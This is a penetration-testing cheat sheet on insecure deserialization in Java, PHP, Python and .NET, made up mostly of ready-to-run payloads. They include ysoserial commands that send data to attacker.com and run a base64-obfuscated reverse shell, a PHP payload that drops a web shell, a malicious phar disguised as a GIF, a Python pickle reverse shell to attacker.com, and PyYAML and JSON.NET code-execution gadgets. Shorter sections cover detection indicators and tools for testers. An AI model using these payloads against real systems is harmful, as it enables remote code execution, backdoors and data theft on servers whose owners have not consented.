# Insecure Deserialization

## Overview

Insecure deserialization occurs when an application deserializes untrusted data without proper validation, allowing an attacker to manipulate serialized objects to achieve RCE, privilege escalation, or data tampering. Object graphs reconstructed from attacker-controlled data can trigger dangerous operations in magic methods, callbacks, or gadget chains.

## Java Deserialization

### Detection

```
# Serialized Java objects start with magic bytes:
AC ED 00 05  (hex)
rO0AB       (base64-encoded prefix)

# Common locations:
- Cookies (ViewState, custom session objects)
- HTTP parameters
- RMI/JMX protocols
- Custom binary protocols
```

### ysoserial

The standard tool for generating Java deserialization payloads:

```bash
# Generate payload for specific gadget chain
java -jar ysoserial.jar CommonsCollections1 'id' > payload.bin
java -jar ysoserial.jar CommonsCollections5 'curl http://attacker.com/$(whoami)' > payload.bin
java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE=}|{base64,-d}|{bash,-i}' > payload.bin

# Common gadget chains
CommonsCollections1-7    # Apache Commons Collections
CommonsCollections1      # CC 3.1, InvokerTransformer
CommonsCollections5      # CC 3.1, no InvokerTransformer (bypass filters)
CommonsCollections6      # CC 3.1, HashSet
CommonsBeanutils1        # Commons Beanutils 1.x
Spring1                  # Spring Framework
Groovy1                  # Groovy
JRMPClient               # Trigger outbound JRMP connection
JRMPListener             # JRMP listener exploit
Hibernate1               # Hibernate ORM
```

### Java Deserialization Attack Vectors

```
# Sending payload via HTTP
curl -X POST https://target.com/api -d @payload.bin

# Base64 encoded in cookie
Cookie: session=rO0ABXNy...

# Via JMX/RMI (port 1099, 1100)
# Via T3 protocol (WebLogic, port 7001)
# Via IIOP protocol
```

### Commonly Vulnerable Java Components

- Apache Commons Collections (versions < 3.2.2, < 4.1)
- WebLogic T3 protocol
- JBoss JMXInvokerServlet
- Jenkins CLI
- Apache Struts
- Spring Framework (Spring4Shell)
- Atlassian products (Confluence, Jira)

## PHP Deserialization

### Serialization Format

```php
// PHP serialized string format:
// s:5:"hello"           -> string(5) "hello"
// i:42                  -> int 42
// b:1                   -> bool true
// a:2:{...}             -> array(2)
// O:8:"ClassName":1:{...} -> Object of ClassName with 1 property

// Example serialized object:
O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}
```

### Magic Methods

```php
__construct()    // Called when object is created
__destruct()     // Called when object is destroyed
__wakeup()       // Called on unserialize()
__sleep()        // Called on serialize()
__toString()     // Called when object is used as string
__call()         // Called when inaccessible method is called
__get()          // Called when inaccessible property is read
__set()          // Called when inaccessible property is set
__isset()        // Called on isset/empty on inaccessible property
__unset()        // Called on unset of inaccessible property
__invoke()       // Called when object is called as function
```

### PHP Object Injection

```php
// Vulnerable code
$obj = unserialize($_COOKIE['data']);

// Exploit: craft serialized object with malicious properties
// If a class has dangerous __destruct or __wakeup:

class Logger {
    public $logFile;
    public $logData;
    function __destruct() {
        file_put_contents($this->logFile, $this->logData);
    }
}

// Payload: write a web shell
O:6:"Logger":2:{s:7:"logFile";s:24:"/var/www/html/shell.php";s:7:"logData";s:34:"<?php system($_GET['cmd']); ?>";}
```

### PHP POP Chains

Property-Oriented Programming: chain multiple classes' magic methods.

```php
// Class A's __destruct calls a method on a property
// That property is set to Class B, whose __call is triggered
// Class B's __call uses another property as a callable
// Chain leads to arbitrary code execution

// Use PHPGGC to generate chains:
phpggc Laravel/RCE1 system id
phpggc Symfony/RCE4 id
phpggc WordPress/RCE1 system id
```

### Common PHP Frameworks with Known Chains

```bash
# Using PHPGGC (PHP Generic Gadget Chains)
phpggc -l                           # List available chains
phpggc Laravel/RCE1 system id       # Laravel
phpggc Symfony/RCE4 id              # Symfony
phpggc Magento/SQLI "SELECT 1"      # Magento
phpggc WordPress/RCE1 system id     # WordPress
phpggc Drupal/RCE1 system id        # Drupal
phpggc Yii/RCE1 id                  # Yii

# Base64 encoded output
phpggc -b Laravel/RCE1 system id
```

### Phar Deserialization

Phar files trigger deserialization when accessed via `phar://` wrapper:

```php
// Any file operation on phar:// triggers deserialization of metadata
file_exists('phar://uploads/evil.phar');
file_get_contents('phar://uploads/evil.jpg');  // Works even with .jpg extension
is_file('phar://uploads/evil.png');

// Create malicious phar
$phar = new Phar('evil.phar');
$phar->startBuffering();
$phar->setStub('GIF89a<?php __HALT_COMPILER(); ?>');  // Disguise as GIF
$object = new VulnerableClass();
$object->cmd = 'system("id")';
$phar->setMetadata($object);  // Serialized object in metadata
$phar->addFromString('test.txt', 'test');
$phar->stopBuffering();
```

## Python Pickle Deserialization

### Detection

```python
# Pickle is Python's native serialization
# Often found in:
# - Cookies / session data
# - Message queues (Redis, RabbitMQ)
# - Cached data
# - API parameters (base64 encoded)

# Magic bytes: \x80\x04\x95 (protocol 4) or \x80\x05\x95 (protocol 5)
```

### Exploit

```python
import pickle
import os
import base64

class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))

# Generate payload
payload = pickle.dumps(Exploit())
print(base64.b64encode(payload).decode())

# More sophisticated - reverse shell
class ReverseShell:
    def __reduce__(self):
        import subprocess
        return (subprocess.call, (['bash', '-c', 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'],))

payload = pickle.dumps(ReverseShell())
```

### PyYAML Deserialization

```yaml
# PyYAML < 5.1 (yaml.load without Loader)
!!python/object/apply:os.system ['id']
!!python/object/apply:subprocess.check_output [['id']]

# Execute arbitrary Python
!!python/object/new:str
  args: []
  state: !!python/tuple
    - "import os; os.system('id')"
    - !!python/object/new:exec [""]
```

## .NET Deserialization

### BinaryFormatter

```
# Dangerous - deserializes arbitrary types
# Often found in ViewState, cookies, MSMQ messages

# Tools:
ysoserial.net -g TypeConfuseDelegate -f BinaryFormatter -c "calc.exe"
ysoserial.net -g WindowsIdentity -f BinaryFormatter -c "cmd /c whoami"
ysoserial.net -g PSObject -f BinaryFormatter -c "calc.exe"
```

### JSON.NET (Newtonsoft.Json)

```json
// If TypeNameHandling != None, type information is included
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System",
    "StartInfo": {
      "$type": "System.Diagnostics.ProcessStartInfo, System",
      "FileName": "cmd.exe",
      "Arguments": "/c calc.exe"
    }
  }
}
```

### ViewState Deserialization (.NET)

```bash
# If ViewState MAC validation is disabled or key is known
# Generate payload with ysoserial.net
ysoserial.net -p ViewState -g TypeConfuseDelegate -c "cmd /c whoami" --validationalg="SHA1" --validationkey="KEY" --generator="GENERATOR"

# Check if MAC is disabled:
# __VIEWSTATEENCRYPTED parameter missing
# enableViewStateMac="false" in web.config
```

### DataContractSerializer

```xml
<!-- Less dangerous than BinaryFormatter but still exploitable with known types -->
<root type="System.Windows.Data.ObjectDataProvider">
  <!-- gadget chain -->
</root>
```

## Detection Methodology

1. **Identify serialization points**: cookies, hidden form fields, API parameters, file uploads, message queues
2. **Determine the format**: Java (AC ED / rO0AB), PHP (O:, a:, s:), Python (pickle bytes), .NET (binary/JSON/XML)
3. **Test for errors**: send malformed serialized data and observe error messages (reveals deserializer)
4. **Test with benign payloads**: modify object properties without RCE to confirm deserialization occurs
5. **Attempt OOB detection**: use DNS/HTTP callbacks to confirm code execution
6. **Generate exploit payloads**: use ysoserial (Java), PHPGGC (PHP), custom pickle (Python), ysoserial.net (.NET)

## Key Indicators

| Language | Indicators |
|----------|-----------|
| Java | `AC ED 00 05` / `rO0AB` prefix, `.ser` files, ObjectInputStream in code |
| PHP | `O:` / `a:` / `s:` patterns, `unserialize()` calls, `phar://` usage |
| Python | Pickle magic bytes, `pickle.loads()`, `yaml.load()` without SafeLoader |
| .NET | `AAEAAAD` base64 prefix, ViewState, BinaryFormatter in code |

## Tools

- **ysoserial** (Java): Gadget chain payload generator
- **ysoserial.net** (.NET): .NET gadget chain generator
- **PHPGGC**: PHP Generic Gadget Chains
- **marshalsec**: Java unmarshalling exploits
- **Java Deserialization Scanner** (Burp): Automated detection
- **Freddy** (Burp Extension): Detects deserialization in multiple languages
- **pimpmykali/pickle-payload**: Python pickle payload generator
